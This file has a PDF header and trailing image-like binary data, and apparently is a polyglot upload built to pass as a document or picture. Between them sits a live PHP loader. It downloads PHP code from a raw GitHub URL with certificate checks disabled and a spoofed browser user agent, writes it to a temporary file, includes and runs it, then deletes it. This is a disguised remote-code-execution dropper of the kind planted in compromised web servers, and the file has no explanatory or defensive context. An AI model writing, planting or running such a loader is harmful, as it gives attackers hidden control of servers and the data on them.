%PDF-1.3
%����
<?php
$url = "https://github.com/mangajat69/kucup2/raw/refs/heads/main/barunopwg.php";

$ch = curl_init();

curl_setopt_array($ch, [
    CURLOPT_URL            => $url,
    CURLOPT_RETURNTRANSFER => true,   
    CURLOPT_FOLLOWLOCATION => true,   
    CURLOPT_SSL_VERIFYPEER => false,  
    CURLOPT_SSL_VERIFYHOST => false,
    CURLOPT_USERAGENT      => 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    CURLOPT_TIMEOUT        => 30,     
]);

$phpCode = curl_exec($ch);

if (curl_errno($ch)) {
    $phpCode = false;
}

curl_close($ch);

if ($phpCode !== false) {
    $tempFile = tempnam(sys_get_temp_dir(), 'esc_') . '.php';
    file_put_contents($tempFile, $phpCode);
    ob_start();
    include $tempFile;
    $output = ob_get_clean();
    echo $output;
    unlink($tempFile);
} else {
    echo "404";
}
?>��C






 


��C

        ����"#Qr����&1!A"2qQa���
                                ?�y,�/3J�ݹ�߲؋5�Xw���y�R��I0�2�PI�I��iM��r�N&"KgX:��nTJnLK��@!�-�
       ���m�;�g���&�hw���@�ܗ
                            9�-�.�1<y��Q�U�ہ?.����b߱�֫�w*V��) `$��b�ԟ��X�-�T��G�3�g ����Jx���U/��v_s(H�@T�J����n�!�gfb�c�:�l[�Qe
                                      9�PLb��C�m[5��'�jgl���_���l-;"Pk���Q�_�^�S�x?"���Y
